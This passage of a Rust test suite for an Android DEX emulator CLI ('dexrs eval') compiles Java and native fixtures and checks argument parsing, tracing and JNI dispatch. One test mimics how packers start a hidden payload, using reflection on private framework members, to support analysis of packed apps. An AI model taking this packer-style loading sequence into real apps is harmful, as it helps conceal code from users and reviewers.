    let parsed = dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap();
    assert_eq!(
        parsed
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "expected returned, got:\nstdout: {}\nstderr: {}",
        run.stdout,
        run.stderr
    );
    let val = dexrs_plugin::WireValue::from_json(parsed.get("value").unwrap()).unwrap();
    assert_eq!(
        val,
        dexrs_plugin::WireValue::string("FROM_DEX42:hello:FROM_ARM64")
    );

    // Also verify `--runidbg` auto-discovery (without explicit `--runidbg-path`).
    let auto_run = dexrs([
        "eval",
        apk_path.to_str().unwrap(),
        "--runidbg",
        "--method",
        "Lpkg/Demo;->run(Ljava/lang/String;)Ljava/lang/String;",
        "--arg",
        "str:world",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(
        auto_run.code, 0,
        "dexrs eval --runidbg auto-discovery failed:\nstdout: {}\nstderr: {}",
        auto_run.stdout, auto_run.stderr
    );
    let parsed_auto = dexrs_plugin::json::JsonValue::parse_compact(auto_run.stdout.trim()).unwrap();
    assert_eq!(
        parsed_auto
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "raw: {}",
        auto_run.stdout
    );
    let val_auto = dexrs_plugin::WireValue::from_json(parsed_auto.get("value").unwrap()).unwrap();
    assert_eq!(
        val_auto,
        dexrs_plugin::WireValue::string("FROM_DEX42:world:FROM_ARM64")
    );
}

/// The framework members packers call between decrypting a payload and starting it, against the
/// base context the platform passes (`ContextImpl`, not a `ContextWrapper`).
#[cfg(all(feature = "vm", unix))]
#[test]
fn eval_cli_installs_a_payload_the_way_packers_do() {
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-packer-install");
    let Some(dex_path) = compile_java_to_dex(
        &scratch,
        "install-dex",
        "Install.java",
        r#"
package pkg;

import android.app.ActivityManager;
import android.app.Application;
import android.app.Service;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.ContextWrapper;
import android.content.Intent;
import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.lang.reflect.Method;
import java.util.ArrayList;
import java.util.List;

public class Install extends Application {
    static StringBuilder out = new StringBuilder();

    static void log(Object value) {
        out.append(value).append(';');
    }

    @Override
    protected void attachBaseContext(Context base) {
        super.attachBaseContext(base);
        log(base instanceof ContextWrapper);
        log(getBaseContext() == base);
        log(base.getApplicationContext() instanceof Application);
    }

    public static String run(Context base) throws Exception {
        // As packers start the app they carry.
        Method attach = Application.class.getDeclaredMethod("attach", Context.class);
        attach.setAccessible(true);
        attach.invoke(new Install(), base);
        new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {}
        };

        File stage = new File(base.getFilesDir(), "stage");
        File done = new File(base.getFilesDir(), "done");
        log(stage.mkdirs());
        File dex = File.createTempFile("abc", ".dex", stage);
        try (FileOutputStream f = new FileOutputStream(dex)) {
            f.write(1);
        }
        log(dex.setReadOnly() && !dex.canWrite() && dex.canRead());
        log(stage.renameTo(done) && !stage.exists());
        File[] moved = done.listFiles((dir, name) -> name.endsWith(".dex"));
        log(moved.length + ":" + moved[0].length());
        log(done.renameTo(new File(done, "inside")));
        try {
            File.createTempFile("ab", null);
        } catch (IllegalArgumentException e) {
            log(e.getMessage());
        }

        List<File> files = new ArrayList<>();
        files.add(moved[0]);
        files.add(stage);
        List<IOException> suppressed = new ArrayList<>();
        Method make = Class.forName("dalvik.system.DexPathList")
                .getDeclaredMethod("makePathElements", List.class, File.class, List.class);
        make.setAccessible(true);
        Object[] elements = (Object[]) make.invoke(null, files, null, suppressed);
        log(elements.length + "/" + suppressed.size());

        log(base.startService(new Intent(base, Service.class)).getClassName());
        try {
            base.startService(new Intent("implicit"));
        } catch (IllegalArgumentException e) {
            log("explicit");
        }
        ActivityManager am = (ActivityManager) base.getSystemService(Context.ACTIVITY_SERVICE);
        log(am.isLowRamDevice());
        log(base.getPackageManager().getInstalledApplications(0).get(0).packageName);
        return out.toString();
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };
    let run = dexrs([
        "eval",
        dex_path.to_str().unwrap(),
        "--method",
        "Lpkg/Install;->run(Landroid/content/Context;)Ljava/lang/String;",
        "--arg",
        "context:",
        "--json",
        "--no-jdk-helper",
    ]);
    let parsed = dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap();
    let value = parsed
        .get("value")
        .and_then(|v| dexrs_plugin::WireValue::from_json(v).ok());
    let want = "false;true;true;true;true;true;1:1;false;Prefix string too short;1/1;\
                android.app.Service;explicit;false;com.example.app;";
    assert_eq!(
        value,
        Some(dexrs_plugin::WireValue::string(want)),
        "{}",
        run.stdout
    );
}

// ---------------------------------------------------------------------------
// Wave 12C: Typed array CLI prefixes (`longs:`, `shorts:`, `chars:`,
// `booleans:`, `floats:`, `doubles:`, `strings:`), CLI `--trace` args parity,
// and `--trace-limit` / `--trace-program-only` / `--trace-include` / `--trace-exclude`
// ---------------------------------------------------------------------------

#[cfg(feature = "vm")]
#[test]
fn eval_cli_typed_array_args_and_long_array_field_mock() {
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-w12c-arrays");
    let Some(dex_path) = compile_java_to_dex(
        &scratch,
        "arrays-dex",
        "T.java",
        r#"
package pkg;

public class T {
    public static long[] arr;

    public static long sumMockedArr() {
        long s = 0;
        for (int i = 0; i < arr.length; i++) s += arr[i];
        return s;
    }

    public static long sumLongs(long[] xs) {
        long s = 0;
        for (long x : xs) s += x;
        return s;
    }

    public static int sumShorts(short[] xs) {
        int s = 0;
        for (short x : xs) s += x;
        return s;
    }

    public static String joinChars(char[] a, char[] b) {
        return new String(a) + "|" + new String(b);
    }

    public static int countTrue(boolean[] xs) {
        int c = 0;
        for (boolean b : xs) if (b) c++;
        return c;
    }

    public static int sumFloatsInt(float[] xs) {
        float s = 0f;
        for (float f : xs) s += f;
        return (int) s;
    }

    public static int sumDoublesInt(double[] xs) {
        double s = 0.0;
        for (double d : xs) s += d;
        return (int) s;
    }

    public static String joinStrings(String[] xs) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < xs.length; i++) {
            if (i > 0) sb.append(':');
            sb.append(xs[i]);
        }
        return sb.toString();
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };
    let dex_s = dex_path.to_str().unwrap();

    // 1. Mock a `[J` static field with `longs:10,0x100,-5` -> 10 + 256 - 5 = 261.
    let run_mock = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lpkg/T;->sumMockedArr()J",
        "--mock",
        "Lpkg/T;->arr:[J=longs:10,0x100,-5",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_mock.code, 0, "stderr: {}", run_mock.stderr);
    let parsed = dexrs_plugin::json::JsonValue::parse_compact(run_mock.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(parsed.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::Long(261)
    );

    // 2. `--arg longs:` (and empty `longs:`)
    let run_longs = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lpkg/T;->sumLongs([J)J",
        "--arg",
        "longs:1,-2,0x100000000",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_longs.code, 0, "stderr: {}", run_longs.stderr);
    let p_longs = dexrs_plugin::json::JsonValue::parse_compact(run_longs.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(p_longs.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::Long(0x1_0000_0000 - 1)
    );

    let run_longs_empty = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lpkg/T;->sumLongs([J)J",
        "--arg",
        "longs:",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(
        run_longs_empty.code, 0,
        "stderr: {}",
        run_longs_empty.stderr
    );
    let p_empty =
        dexrs_plugin::json::JsonValue::parse_compact(run_longs_empty.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(p_empty.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::Long(0)
    );

    // 3. `--arg shorts:`
    let run_shorts = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lpkg/T;->sumShorts([S)I",
        "--arg",
        "shorts:10,-2,0x20",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_shorts.code, 0, "stderr: {}", run_shorts.stderr);
    let p_shorts = dexrs_plugin::json::JsonValue::parse_compact(run_shorts.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(p_shorts.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::Int(40)
    );

    // 4. `--arg chars:` (UTF-16 + \uXXXX) and `--arg chars:codes:`
    let run_chars = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lpkg/T;->joinChars([C[C)Ljava/lang/String;",
        "--arg",
        r"chars:Hi\u0021",
        "--arg",
        "chars:codes:65,0x42",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_chars.code, 0, "stderr: {}", run_chars.stderr);
    let p_chars = dexrs_plugin::json::JsonValue::parse_compact(run_chars.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(p_chars.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::string("Hi!|AB")
    );

    // 5. `--arg booleans:`
    let run_bools = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lpkg/T;->countTrue([Z)I",
        "--arg",
        "booleans:true,false,1,0,true",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_bools.code, 0, "stderr: {}", run_bools.stderr);
    let p_bools = dexrs_plugin::json::JsonValue::parse_compact(run_bools.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(p_bools.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::Int(3)
    );

    // 6. `--arg floats:`
    let run_floats = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lpkg/T;->sumFloatsInt([F)I",
        "--arg",
        "floats:1.5,2.5,3.0",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_floats.code, 0, "stderr: {}", run_floats.stderr);
    let p_floats = dexrs_plugin::json::JsonValue::parse_compact(run_floats.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(p_floats.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::Int(7)
    );

    // 7. `--arg doubles:`
    let run_doubles = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lpkg/T;->sumDoublesInt([D)I",
        "--arg",
        "doubles:10.25,20.75",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_doubles.code, 0, "stderr: {}", run_doubles.stderr);
    let p_doubles =
        dexrs_plugin::json::JsonValue::parse_compact(run_doubles.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(p_doubles.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::Int(31)
    );

    // 8. `--arg strings:` (with \uXXXX unescaping and empty `strings:`)
    let run_strings = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lpkg/T;->joinStrings([Ljava/lang/String;)Ljava/lang/String;",
        "--arg",
        r"strings:alpha,\u0042eta,gamma",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_strings.code, 0, "stderr: {}", run_strings.stderr);
    let p_strings =
        dexrs_plugin::json::JsonValue::parse_compact(run_strings.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(p_strings.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::string("alpha:Beta:gamma")
    );

    let run_strings_empty = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lpkg/T;->joinStrings([Ljava/lang/String;)Ljava/lang/String;",
        "--arg",
        "strings:",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(
        run_strings_empty.code, 0,
        "stderr: {}",
        run_strings_empty.stderr
    );
    let p_strings_empty =
        dexrs_plugin::json::JsonValue::parse_compact(run_strings_empty.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(p_strings_empty.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::string("")
    );
}

#[cfg(feature = "vm")]
#[test]
fn eval_cli_trace_args_parity_and_trace_filters() {
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-w12c-trace");
    let Some(dex_path) = compile_java_to_dex(
        &scratch,
        "trace-dex",
        "TraceDemo.java",
        r"
package pkg;

public class TraceDemo {
    public static int progA(int x) { return x + 1; }
    public static int progNoise(int x) { return x + 2; }
    public static int progB(int x) { return x + 3; }

    public static int run(int n) {
        int acc = 0;
        for (int i = 0; i < n; i++) {
            acc += Math.abs(-i);
        }
        acc = progA(acc);
        acc = progNoise(acc);
        acc = progB(acc);
        return acc;
    }
}
",
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };
    let dex_s = dex_path.to_str().unwrap();

    // 1. Human `--trace` + `--trace-program-only`: displays call arguments cleanly.
    let human = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lpkg/TraceDemo;->run(I)I",
        "--arg",
        "5",
        "--trace-program-only",
        "--no-jdk-helper",
    ]);
    assert_eq!(human.code, 0, "stderr: {}", human.stderr);
    assert!(
        human
            .stdout
            .contains("[0] Lpkg/TraceDemo;->run(I)I (5) = 16"),
        "expected root args in human trace:\n{}",
        human.stdout
    );
    assert!(
        human
            .stdout
            .contains("[1] Lpkg/TraceDemo;->progA(I)I (10) = 11"),
        "expected nested call args in human trace:\n{}",
        human.stdout
    );
    assert!(
        !human.stdout.contains("Ljava/lang/Math;->abs"),
        "JDK calls should be filtered out:\n{}",
        human.stdout
    );

    // 2. `--trace-limit unlimited --json`: records all 1 + 600 + 3 = 604 calls (> 512!)
    //    AND populates both `args` (parity with MCP) and `args_summary`!
    let unlimited = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lpkg/TraceDemo;->run(I)I",
        "--arg",
        "600",
        "--fuel",
        "1000000",
        "--trace-limit",
        "unlimited",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(unlimited.code, 0, "stderr: {}", unlimited.stderr);
    let p_unlim = dexrs_plugin::json::JsonValue::parse_compact(unlimited.stdout.trim()).unwrap();
    let trace_items = p_unlim.get("trace").unwrap().items();
    assert_eq!(trace_items.len(), 604);
    assert_eq!(
        trace_items[0]
            .get("args")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("600")
    );
    assert_eq!(
        trace_items[0]
            .get("args_summary")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("600")
    );

    // 3. `--trace-limit 5 --trace-program-only --json`: skips 600 JDK calls BEFORE limit 5.
    let prog_only = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lpkg/TraceDemo;->run(I)I",
        "--arg",
        "600",
        "--fuel",
        "1000000",
        "--trace-limit",
        "5",
        "--trace-program-only",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(prog_only.code, 0, "stderr: {}", prog_only.stderr);
    let p_prog = dexrs_plugin::json::JsonValue::parse_compact(prog_only.stdout.trim()).unwrap();
    let prog_items = p_prog.get("trace").unwrap().items();
    assert_eq!(prog_items.len(), 4);

    // 4. `--trace-include` + `--trace-exclude` (exclude wins over include).
    let filtered = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lpkg/TraceDemo;->run(I)I",
        "--arg",
        "10",
        "--trace-include",
        "pkg.TraceDemo.prog",
        "--trace-exclude",
        "progNoise",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(filtered.code, 0, "stderr: {}", filtered.stderr);
    let p_filt = dexrs_plugin::json::JsonValue::parse_compact(filtered.stdout.trim()).unwrap();
    let filt_methods: Vec<String> = p_filt
        .get("trace")
        .unwrap()
        .items()
        .iter()
        .map(|e| {
            e.get("method")
                .and_then(dexrs_plugin::json::JsonValue::as_string)
                .unwrap()
        })
        .collect();
    assert_eq!(
        filt_methods,
        vec!["Lpkg/TraceDemo;->progA(I)I", "Lpkg/TraceDemo;->progB(I)I",]
    );
    assert_eq!(
        p_filt.get("trace").unwrap().items()[0]
            .get("args")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("45")
    );
}

#[cfg(feature = "vm")]
#[test]
fn eval_cli_rejects_double_sign_hex_and_avoids_double_unicode_unescape() {
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-w12-fix-hex-unicode");
    // Build a DEX method literally named `\u0041` (6 ASCII chars, NOT `A`).
    let target_dex = scratch.join("literal-escape.dex");
    std::fs::write(
        &target_dex,
        build_unicode_int_return_dex("Lpkg/Target;", r"\u0041", 77),
    )
    .unwrap();
    let dex_s = target_dex.to_str().unwrap();

    // 1. Double-sign hex literals must be rejected with usage error (exit code 2).
    for bad_arg in ["i:-0x-10", "j:0x+10", "b:-0x-1", "s:0x+10", "ints:-0x-10"] {
        let bad = dexrs([
            "eval",
            dex_s,
            "--method",
            r"Lpkg/Target;->\u005cu0041()I",
            "--arg",
            bad_arg,
            "--no-jdk-helper",
        ]);
        assert_eq!(
            bad.code, 2,
            "expected usage error for `{bad_arg}`, stdout: {}, stderr: {}",
            bad.stdout, bad.stderr
        );
    }

    // 2. Single-pass `\uXXXX` unescaping: `\u005cu0041` decodes ONCE to literal `\u0041`
    //    and matches the DEX method named `\u0041` (never double-unescaped to `A`).
    let run_full = dexrs([
        "eval",
        dex_s,
        "--method",
        r"Lpkg/Target;->\u005cu0041()I",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_full.code, 0, "stderr: {}", run_full.stderr);
    let parsed_full = dexrs_plugin::json::JsonValue::parse_compact(run_full.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(parsed_full.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::Int(77)
    );

    let run_cn = dexrs([
        "eval",
        dex_s,
        "--class",
        "pkg.Target",
        "--name",
        r"\u005cu0041",
        "--sig",
        "()I",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_cn.code, 0, "stderr: {}", run_cn.stderr);
    let parsed_cn = dexrs_plugin::json::JsonValue::parse_compact(run_cn.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(parsed_cn.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::Int(77)
    );
}

#[cfg(feature = "vm")]
#[test]
fn eval_cli_setup_call_preserves_missing_env_and_trace() {
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-w12-setup-missing-env");
    let Some(dex_path) = compile_java_to_dex(
        &scratch,
        "setup-diag-dex",
        "SetupDiag.java",
        r#"
package pkg;

public class SetupDiag {
    private static int STATE = 0;

    public static void initPure() {
        STATE = 42;
    }

    public static void initNative() {
        System.loadLibrary("setupdiag");
        STATE = 42;
    }

    public static int compute() {
        return STATE;
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };

    // 1. Always verify `--trace` captures setup calls before the main call.
    let trace_run = dexrs([
        "eval",
        dex_path.to_str().unwrap(),
        "--setup-call",
        "Lpkg/SetupDiag;->initPure()V",
        "--method",
        "Lpkg/SetupDiag;->compute()I",
        "--trace",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(trace_run.code, 0, "stderr: {}", trace_run.stderr);
    let parsed_trace =
        dexrs_plugin::json::JsonValue::parse_compact(trace_run.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(parsed_trace.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::Int(42)
    );
    let trace_methods: Vec<String> = parsed_trace
        .get("trace")
        .unwrap()
        .items()
        .iter()
        .filter_map(|e| {
            e.get("method")
                .and_then(dexrs_plugin::json::JsonValue::as_string)
        })
        .collect();
    assert!(
        trace_methods
            .iter()
            .any(|m| m == "Lpkg/SetupDiag;->initPure()V")
            && trace_methods
                .iter()
                .any(|m| m == "Lpkg/SetupDiag;->compute()I"),
        "expected setup and main calls in trace: {trace_methods:?}"
    );

    // 2. With runidbg + NDK clang: verify `JNI_OnLoad` missing_env diagnostics from a
    //    setup call's `System.loadLibrary` are preserved in the final report!
    #[cfg(unix)]
    {
        let Ok(runidbg_cli) = dexrs::commands::runidbg::locate_runidbg_cli(None) else {
            return;
        };
        let Some(ndk_clang) = find_ndk_aarch64_clang() else {
            return;
        };
        let c_src = scratch.join("setupdiag.c");
        std::fs::write(
            &c_src,
            r#"
#include <jni.h>
#include <fcntl.h>
#include <unistd.h>

JNIEXPORT jint JNICALL JNI_OnLoad(JavaVM *vm, void *reserved) {
    (void)vm;
    (void)reserved;
    int fd = open("/nonexistent/setup_probe_marker", O_RDONLY);
    if (fd >= 0) close(fd);
    return JNI_VERSION_1_6;
}
"#,
        )
        .unwrap();
        let so_path = scratch.join("libsetupdiag.so");
        let cc_out = Command::new(&ndk_clang)
            .args(["-shared", "-fPIC", "-O2", "-o"])
            .arg(&so_path)
            .arg(&c_src)
            .output()
            .unwrap();
        assert!(
            cc_out.status.success(),
            "clang failed: {}",
            String::from_utf8_lossy(&cc_out.stderr)
        );
        let apk_path = scratch.join("setupdiag.apk");
        std::fs::write(
            &apk_path,
            stored_zip(&[
                (b"classes.dex", &std::fs::read(&dex_path).unwrap()),
                (
                    b"lib/arm64-v8a/libsetupdiag.so",
                    &std::fs::read(&so_path).unwrap(),
                ),
            ]),
        )
        .unwrap();

        let run = dexrs([
            "eval",
            apk_path.to_str().unwrap(),
            "--runidbg-path",
            runidbg_cli.to_str().unwrap(),
            "--setup-call",
            "Lpkg/SetupDiag;->initNative()V",
            "--method",
            "Lpkg/SetupDiag;->compute()I",
            "--json",
            "--no-jdk-helper",
        ]);
        assert_eq!(run.code, 0, "stderr: {}", run.stderr);
        let parsed = dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap();
        assert_eq!(
            dexrs_plugin::WireValue::from_json(parsed.get("value").unwrap()).unwrap(),
            dexrs_plugin::WireValue::Int(42)
        );
        let missing = parsed
            .get("missing_env")
            .expect("missing_env from setup_call JNI_OnLoad must be preserved")
            .items();
        assert!(
            missing.iter().any(|entry| {
                entry
                    .get("name")
                    .and_then(dexrs_plugin::json::JsonValue::as_string)
                    .as_deref()
                    == Some("/nonexistent/setup_probe_marker")
            }),
            "expected /nonexistent/setup_probe_marker in missing_env, got: {}",
            run.stdout
        );
    }
}

#[cfg(all(feature = "vm", unix))]
#[test]
fn eval_cli_runidbg_64bit_long_exact_overloaded_dispatch_and_fp_registers() {
    let Ok(runidbg_cli) = dexrs::commands::runidbg::locate_runidbg_cli(None) else {
        eprintln!("skipped: runidbg-cli not available");
        return;
    };
    let Some(ndk_clang) = find_ndk_aarch64_clang() else {
        eprintln!("skipped: Android NDK aarch64-linux-android*-clang not available");
        return;
    };

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-w12-runidbg-abi");
    let Some(dex_path) = compile_java_to_dex(
        &scratch,
        "abi-dex",
        "AbiDemo.java",
        r#"
package pkg;

public class AbiDemo {
    public static native long xorLong(long a, long b);
    public static native String overload(int x);
    public static native String overload(String s);
    public static native String overload(long unregistered);
    public static native float addFloat(float a, float b);
    public static native double addDouble(double a, double b);

    public static long runXor(long a, long b) {
        System.loadLibrary("abidemo");
        return xorLong(a, b);
    }
    public static String runOverloadInt(int x) {
        System.loadLibrary("abidemo");
        return overload(x);
    }
    public static String runOverloadStr(String s) {
        System.loadLibrary("abidemo");
        return overload(s);
    }
    public static String runOverloadUnregistered(long v) {
        System.loadLibrary("abidemo");
        return overload(v);
    }
    public static float runAddFloat(float a, float b) {
        System.loadLibrary("abidemo");
        return addFloat(a, b);
    }
    public static double runAddDouble(double a, double b) {
        System.loadLibrary("abidemo");
        return addDouble(a, b);
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };

    let c_src = scratch.join("abidemo.c");
    std::fs::write(
        &c_src,
        r#"
#include <jni.h>

static jlong native_xor_long(JNIEnv *env, jclass cls, jlong a, jlong b) {
    (void)env;
    (void)cls;
    return a ^ b;
}

static jstring native_overload_int(JNIEnv *env, jclass cls, jint x) {
    (void)cls;
    (void)x;
    return (*env)->NewStringUTF(env, "OVERLOAD_INT");
}

static jstring native_overload_str(JNIEnv *env, jclass cls, jstring s) {
    (void)cls;
    (void)s;
    return (*env)->NewStringUTF(env, "OVERLOAD_STR");
}

static jfloat native_add_float(JNIEnv *env, jclass cls, jfloat a, jfloat b) {
    (void)env;
    (void)cls;
    return a + b;
}

static jdouble native_add_double(JNIEnv *env, jclass cls, jdouble a, jdouble b) {
    (void)env;
    (void)cls;
    return a + b;
}

JNIEXPORT jint JNICALL JNI_OnLoad(JavaVM *vm, void *reserved) {
    (void)reserved;
    JNIEnv *env = NULL;
    if ((*vm)->GetEnv(vm, (void **)&env, JNI_VERSION_1_6) != JNI_OK) {
        return JNI_ERR;
    }
    jclass cls = (*env)->FindClass(env, "pkg/AbiDemo");
    if (!cls) {
        return JNI_ERR;
    }
    JNINativeMethod methods[] = {
        {"xorLong", "(JJ)J", (void *)native_xor_long},
        {"overload", "(I)Ljava/lang/String;", (void *)native_overload_int},
        {"overload", "(Ljava/lang/String;)Ljava/lang/String;", (void *)native_overload_str},
        {"addFloat", "(FF)F", (void *)native_add_float},
        {"addDouble", "(DD)D", (void *)native_add_double},
    };
    if ((*env)->RegisterNatives(env, cls, methods, 5) != JNI_OK) {
        return JNI_ERR;
    }
    return JNI_VERSION_1_6;
}
"#,
    )
    .unwrap();

    let so_path = scratch.join("libabidemo.so");
    let cc_out = Command::new(&ndk_clang)
        .args(["-shared", "-fPIC", "-O2", "-o"])
        .arg(&so_path)
        .arg(&c_src)
        .output()
        .unwrap();
    assert!(
        cc_out.status.success(),
        "clang failed: {}",
        String::from_utf8_lossy(&cc_out.stderr)
    );

    let apk_path = scratch.join("abidemo.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"classes.dex", &std::fs::read(&dex_path).unwrap()),
            (
                b"lib/arm64-v8a/libabidemo.so",
                &std::fs::read(&so_path).unwrap(),
            ),
        ]),
    )
    .unwrap();
    let apk_s = apk_path.to_str().unwrap();
    let cli_s = runidbg_cli.to_str().unwrap();

    // 1. Exact 64-bit `long` round-trip (negative `-2L` + `> 2^53` `0x0123456789abcdefL`).
    let a: i64 = -2;
    let b: i64 = 0x0123_4567_89ab_cdef;
    let expected = a ^ b;
    let run_long = dexrs([
        "eval",
        apk_s,
        "--runidbg-path",
        cli_s,
        "--method",
        "Lpkg/AbiDemo;->runXor(JJ)J",
        "--arg",
        "j:-2",
        "--arg",
        "j:0x0123456789abcdef",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_long.code, 0, "stderr: {}", run_long.stderr);
    let parsed_long = dexrs_plugin::json::JsonValue::parse_compact(run_long.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(parsed_long.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::Long(expected),
        "64-bit long precision lost! raw: {}",
        run_long.stdout
    );

    // 2. Overloaded native methods dispatch strictly by exact signature.
    let run_ov_int = dexrs([
        "eval",
        apk_s,
        "--runidbg-path",
        cli_s,
        "--method",
        "Lpkg/AbiDemo;->runOverloadInt(I)Ljava/lang/String;",
        "--arg",
        "1",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_ov_int.code, 0, "stderr: {}", run_ov_int.stderr);
    let p_int = dexrs_plugin::json::JsonValue::parse_compact(run_ov_int.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(p_int.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::string("OVERLOAD_INT")
    );

    let run_ov_str = dexrs([
        "eval",
        apk_s,
        "--runidbg-path",
        cli_s,
        "--method",
        "Lpkg/AbiDemo;->runOverloadStr(Ljava/lang/String;)Ljava/lang/String;",
        "--arg",
        "str:hi",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_ov_str.code, 0, "stderr: {}", run_ov_str.stderr);
    let p_str = dexrs_plugin::json::JsonValue::parse_compact(run_ov_str.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(p_str.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::string("OVERLOAD_STR")
    );

    // Unregistered overload `(J)Ljava/lang/String;` must NOT fall back to `overload(I)`.
    let run_ov_miss = dexrs([
        "eval",
        apk_s,
        "--runidbg-path",
        cli_s,
        "--method",
        "Lpkg/AbiDemo;->runOverloadUnregistered(J)Ljava/lang/String;",
        "--arg",
        "j:5",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_ov_miss.code, 0, "stderr: {}", run_ov_miss.stderr);
    let p_miss = dexrs_plugin::json::JsonValue::parse_compact(run_ov_miss.stdout.trim()).unwrap();
    assert_eq!(
        p_miss
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("refused"),
        "unregistered overload must refuse instead of invoking wrong overload: {}",
        run_ov_miss.stdout
    );

    // 3. `float` and `double` arguments and results travel in the FP registers.
    for (method, args, want) in [
        (
            "Lpkg/AbiDemo;->runAddFloat(FF)F",
            ["f:1.5", "f:2.25"],
            dexrs_plugin::WireValue::Float(3.75f32.to_bits()),
        ),
        (
            "Lpkg/AbiDemo;->runAddDouble(DD)D",
            ["d:1.5", "d:2.25"],
            dexrs_plugin::WireValue::Double(3.75f64.to_bits()),
        ),
    ] {
        let run_fp = dexrs([
            "eval",
            apk_s,
            "--runidbg-path",
